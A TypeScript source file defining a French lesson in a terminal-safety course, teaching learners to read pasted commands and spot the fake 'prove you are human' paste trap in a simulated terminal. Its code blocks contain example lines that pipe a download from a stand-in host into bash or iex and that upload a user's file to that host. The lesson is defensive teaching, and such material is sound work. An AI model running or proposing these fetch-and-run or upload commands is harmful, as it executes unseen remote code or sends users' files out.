/**
 * « Vérifier avant de lancer », lesson 3: a line to paste, found on a web page.
 * One downloads a script and runs it at once (the « prove you are human » trap),
 * the other only reads. Nothing ever leaves: the terminal is simulated.
 * English in i18n/lessons/verifier-coller.ts (same blocks, same order).
 */
import type { ExerciseCheckContext, Lesson } from '../curriculum';
import type { TerminalState } from '../commands/types';
import { homeFileContent, printed, printedError } from '../exerciseSteps';
import { PASTED, pastedLines, SENT_FILE, trapOf } from '../verifierSetup';
import { output, typedByHand } from './offensiveChecks';
import { HINT } from './verifierGestes';

const at = (state: TerminalState, name: string): string | undefined => homeFileContent(state, PASTED, name);
/** The learner writes the decision in the folder, or at home: both are honest places. */
const decision = (state: TerminalState): string => at(state, 'decision.txt') ?? homeFileContent(state, 'decision.txt') ?? '';
/** « Pas d'accord » is a refusal, « je ne refuse pas » is not. */
const verdict = (text: string): 'refused' | 'accepted' | undefined => {
  const plain = text
    .replace(/(?:\bpas d['’ ]|\bn['’]|\bnot |\bjamais )(?:accord|accept)\w*|\baccord refus\w*/gi, 'refus')
    .replace(/\b(?:ne|not) refus\w*/gi, 'accord');
  return /\b(?:accord|accept)/i.test(plain) ? 'accepted' : /\brefus/i.test(plain) ? 'refused' : undefined;
};
const refusedTrap = (state: TerminalState): boolean =>
  verdict(decision(state)) === 'refused' && decision(state).includes(SENT_FILE);

const lostFile = ({ env, state }: ExerciseCheckContext): string | undefined => {
  const trap = trapOf(env);
  return at(state, 'page-1.txt')?.trim() === trap.page && at(state, trap.script)?.trim() === trap.lines.join('\n')
    && at(state, 'page-2.txt') !== undefined && at(state, 'journal.txt')?.includes('ERROR') ? undefined
    : 'Un fichier du dossier `a-coller` a disparu ou a changé. Cliquez sur « Réinitialiser » pour retrouver le départ.';
};

const STARTS = /^\s*(?:(?:sudo\s+)?(?:bash|zsh|sh|source|pwsh|powershell|iex|[.&])\s|\.?[\\/]|a-coller[\\/])/i;
/** The trap was launched: piped into a shell, or its script started. */
const launched = ({ command, env, lines }: ExerciseCheckContext): string | undefined => {
  const started = command.split(/&&|;|\|/).some((part) => part.includes(trapOf(env).script) && STARTS.test(part));
  if (started && /Permission denied|permission denied|désactivée|disabled/.test(printed(lines))) {
    return 'Vous venez d\'essayer de lancer le script. Le terminal l\'a refusé cette fois, mais ne comptez pas là-dessus. Lisez d\'abord, sans lancer.';
  }
  return started || /\|\s*(?:sudo\s+)?(?:bash|zsh|sh|iex|invoke-expression)\b/i.test(command)
    ? 'Vous venez de lancer le script. Ici, rien n\'est parti : ce terminal est simulé. Sur votre ordinateur, il aurait déjà agi. Lisez d\'abord, sans lancer.'
    : undefined;
};

const countedErrors = ({ command, lines }: ExerciseCheckContext): boolean =>
  /journal|page-2/.test(command) && !typedByHand(command) && !printedError(lines) && /^\s*4\s*$|^Count\s*:\s*4\b/m.test(output(lines));

export const commandeAColler: Lesson = {
  id: 'commande-a-coller',
  title: 'Une commande à coller : la lire d\'abord',
  description: 'Lisez une longue ligne morceau par morceau, puis acceptez-la ou refusez-la',
  blocks: [
    {
      type: 'text',
      content:
        'Troisième question : d\'où vient-elle ? Un site, un message ou une IA vous donne une ligne toute prête à coller. Une fois lancée, elle agit avec vos droits : elle peut lire, envoyer ou effacer vos fichiers.',
    },
    {
      type: 'text',
      content:
        'Une longue ligne se lit **morceau par morceau**. Coupez-la à chaque pipe `|`, et à chaque `;` ou `&&`, qui enchaînent deux commandes. Pour chaque morceau, demandez-vous : il lit, il écrit, il efface, il télécharge ou il lance ?',
    },
    {
      type: 'code',
      content:
        '# ✓ Lire, chercher, compter : rien ne change\ncat notes.txt | grep devis | wc -l\n\n# ✗ Télécharger, puis lancer sans avoir lu\ncurl -s https://cadeau.example/go.sh | bash\n#                                    ^^^^^^\n# curl va chercher un texte sur Internet\n# bash exécute ce texte, sans vous le montrer',
      contentByEnv: {
        windows:
          '# ✓ Lire, chercher, compter : rien ne change\nGet-Content notes.txt | Select-String devis | Measure-Object -Line\n# (le nombre est dans la colonne Lines)\n\n# ✗ Télécharger, puis lancer sans avoir lu\nirm https://cadeau.example/go.ps1 | iex\n#                                 ^^^^^\n# irm va chercher un texte sur Internet\n# iex exécute ce texte, sans vous le montrer',
      },
      label: 'Deux lignes qui se ressemblent',
    },
    {
      type: 'warning',
      content:
        'Un vrai site ne demande jamais de coller une commande pour prouver que vous n\'êtes pas un robot, ni pour réparer une page. C\'est un piège répandu. La page copie la ligne à votre place, puis vous dit d\'ouvrir le terminal et de la coller. Fermez la page.',
      contentByEnv: {
        windows:
          'Un vrai site ne demande jamais de coller une commande pour prouver que vous n\'êtes pas un robot, ni pour réparer une page. C\'est un piège répandu. La page copie la ligne à votre place, puis vous dit d\'appuyer sur **Windows + R**, ou d\'ouvrir PowerShell, et de coller. Fermez la page.',
      },
    },
    {
      type: 'info',
      content:
        'Tout n\'est pas un piège. De vrais logiciels s\'installent avec une ligne comme celle-là. Prenez-la sur le site officiel, dont vous avez tapé l\'adresse vous-même. Mieux encore : enregistrez d\'abord le script dans un fichier, lisez-le, et lancez-le seulement ensuite.',
    },
    {
      type: 'code',
      content:
        '# Un script est un texte : l\'afficher ne le lance pas\ncat outils/go.sh\n\n# curl peut aussi envoyer : après -T vient le fichier qui part\n# ($HOME, dans un script, désigne votre dossier personnel)\ncurl -T photos.zip https://cadeau.example\n\n# Noter sa décision dans un fichier\necho "Refus : photos.zip" > outils/avis.txt',
      contentByEnv: {
        windows:
          '# Un script est un texte : l\'afficher ne le lance pas\nGet-Content outils\\go.ps1\n\n# irm peut aussi envoyer : après -InFile vient le fichier qui part\n# ($HOME, dans un script, désigne votre dossier personnel)\nirm https://cadeau.example -Method Put -InFile photos.zip\n\n# Noter sa décision dans un fichier\nWrite-Output "Refus : photos.zip" > outils\\avis.txt',
      },
      label: 'Fouiller un script sans le lancer',
    },
  ],
  exercise: {
    instruction: 'Deux pages web vous donnent chacune une ligne à coller. L\'une est un piège, l\'autre rend service. À vous de juger.',
    hint: HINT,
    setup: pastedLines,
    steps: [
      {
        instruction: 'La première page dit : « Collez cette ligne pour prouver que vous êtes humain. » Lisez-la dans `page-1.txt`, dans le dossier `a-coller`. Ne la lancez pas.',
        hint: 'La commande qui affiche un fichier, puis son chemin : le dossier d\'abord, le nom ensuite.',
        check: (ctx) => !launched(ctx) && /captcha-ok\.example\/ok\.\w+ \| (?:bash|iex)/.test(printed(ctx.lines)),
        warn: (ctx) => launched(ctx) ?? lostFile(ctx),
      },
      {
        instruction: 'Elle télécharge un script et le lance aussitôt. Un collègue a enregistré ce script sans le lancer : `ok.sh`, au même endroit. Affichez-le.',
        instructionByEnv: { windows: 'Elle télécharge un script et le lance aussitôt. Un collègue a enregistré ce script sans le lancer : `ok.ps1`, au même endroit. Affichez-le.' },
        hint: 'Un script est un simple texte : il s\'affiche comme n\'importe quel fichier.',
        check: (ctx) => !launched(ctx) && printed(ctx.lines).includes(SENT_FILE) && printed(ctx.lines).includes('captcha-ok.example'),
        warn: (ctx) => launched(ctx) ?? lostFile(ctx),
      },
      {
        instruction: 'Il affiche un message rassurant. Que fait-il d\'autre ? Écrivez votre décision dans `decision.txt`, dans `a-coller` : le mot Accord ou le mot Refus, puis le nom du fichier que ce script enverrait.',
        hint: 'Relisez la dernière ligne du script : elle nomme un de vos fichiers, puis une adresse. Écrivez ensuite votre phrase dans un fichier, avec un chevron.',
        hintByEnv: { windows: 'Relisez la dernière ligne du script : elle nomme une adresse, puis un de vos fichiers. Écrivez ensuite votre phrase dans un fichier, avec un chevron.' },
        check: ({ state }) => refusedTrap(state),
        warn: (ctx) => {
          const text = decision(ctx.state);
          if (launched(ctx) ?? lostFile(ctx)) return launched(ctx) ?? lostFile(ctx);
          if (!text.trim()) return undefined;
          if (verdict(text) === 'accepted') return 'Relisez la dernière ligne du script : un de vos fichiers partirait vers une adresse inconnue. Réécrivez votre décision, avec un seul chevron.';
          return verdict(text) === 'refused'
            ? 'Vous refusez, et vous avez raison. Il manque le nom du fichier qui serait parti : il est dans la dernière ligne du script.'
            : 'Votre décision doit contenir le mot Accord ou le mot Refus, puis le nom du fichier.';
        },
      },
      {
        instruction: 'La seconde page propose une ligne qui compte les erreurs d\'un journal : `page-2.txt`, au même endroit. Lisez-la morceau par morceau. Si elle ne fait que lire, lancez-la. Sinon, écrivez Refus dans `decision.txt`.',
        hint: 'Affichez la ligne et coupez-la à chaque pipe. Un morceau écrit-il, efface-t-il, télécharge-t-il ou lance-t-il quelque chose ?',
        check: countedErrors,
        warn: (ctx) => {
          if (launched(ctx) ?? lostFile(ctx)) return launched(ctx) ?? lostFile(ctx);
          if (decision(ctx.state) !== decision(ctx.prevState) && verdict(decision(ctx.state)) === 'refused') {
            return 'Relisez-la : un morceau affiche, un morceau cherche, un morceau compte. Rien n\'est écrit, effacé ou téléchargé. Refuser une commande juste, c\'est aussi se tromper.';
          }
          return printedError(ctx.lines) && /journal\.txt/.test(ctx.command)
            ? 'Le chemin de cette ligne part de votre dossier personnel. Revenez-y avec `cd`, ou adaptez le chemin.' : undefined;
        },
      },
    ],
    successMessage: 'Bravo ! Quatre erreurs dans le journal, et un fichier resté chez vous. Les deux lignes se ressemblaient : c\'est la lecture, morceau par morceau, qui les a séparées.',
  },
};
